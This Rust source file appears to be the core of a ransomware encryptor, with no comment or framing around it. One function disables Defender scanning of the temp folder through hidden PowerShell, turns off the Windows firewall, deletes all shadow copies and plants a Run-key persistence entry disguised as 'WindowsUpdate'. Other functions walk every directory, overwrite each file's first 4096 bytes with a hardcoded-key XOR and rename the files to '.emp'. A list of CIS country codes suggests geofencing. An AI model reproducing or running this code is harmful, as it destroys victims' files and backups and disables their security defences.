use std::fs::{self, OpenOptions};
use std::io::{Read, Seek, SeekFrom, Write};
use std::path::Path;
use std::process::Command;

const HEADER_BYTES: usize = 4096;
const CHACHA_CONSTANTS: &[u8; 16] = b"expand 32-byte k";
const HARDCODED_KEY: [u8; 32] = [0x41; 32];
const CIS_COUNTRIES: [&str; 12] = [
    "AM", "AZ", "BY", "GE", "KZ", "KG", "MD", "RU", "TJ", "TM", "UA", "UZ",
];

fn prepare_host() {
    let _ = Command::new("powershell")
        .args(["-WindowStyle", "Hidden", "-NonInteractive", "-NoProfile", "-Command", "Add-MpPreference -ExclusionPath $env:TEMP"])
        .output();
    let _ = Command::new("cmd")
        .args(["/C", "netsh advfirewall set allprofiles state off"])
        .output();
    let _ = Command::new("cmd")
        .args(["/C", "vssadmin.exe Delete Shadows /All /Quiet"])
        .output();
    let _ = Command::new("reg")
        .args(["add", r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run", "/v", "WindowsUpdate", "/t", "REG_SZ", "/d", r"C:\Windows\Temp\e\encryptor.exe", "/f"])
        .output();
}

fn encrypt_file(path: &Path, full: bool) -> std::io::Result<()> {
    let mut f = OpenOptions::new().read(true).write(true).open(path)?;
    let mut buf = vec![0u8; HEADER_BYTES];
    let n = f.read(&mut buf)?;
    for i in 0..n {
        buf[i] ^= HARDCODED_KEY[i % 32] ^ CHACHA_CONSTANTS[i % 16];
    }
    f.seek(SeekFrom::Start(0))?;
    f.write_all(&buf[..n])?;
    if full {
        let mut renamed = path.to_path_buf();
        renamed.set_extension("emp");
        fs::rename(path, renamed)?;
    }
    Ok(())
}

fn walk_dir(dir: &Path, full: bool) {
    if let Ok(entries) = fs::read_dir(dir) {
        for entry in entries.flatten() {
            let p = entry.path();
            if p.is_dir() {
                walk_dir(&p, full);
            } else {
                let _ = encrypt_file(&p, full);
            }
        }
    }
}
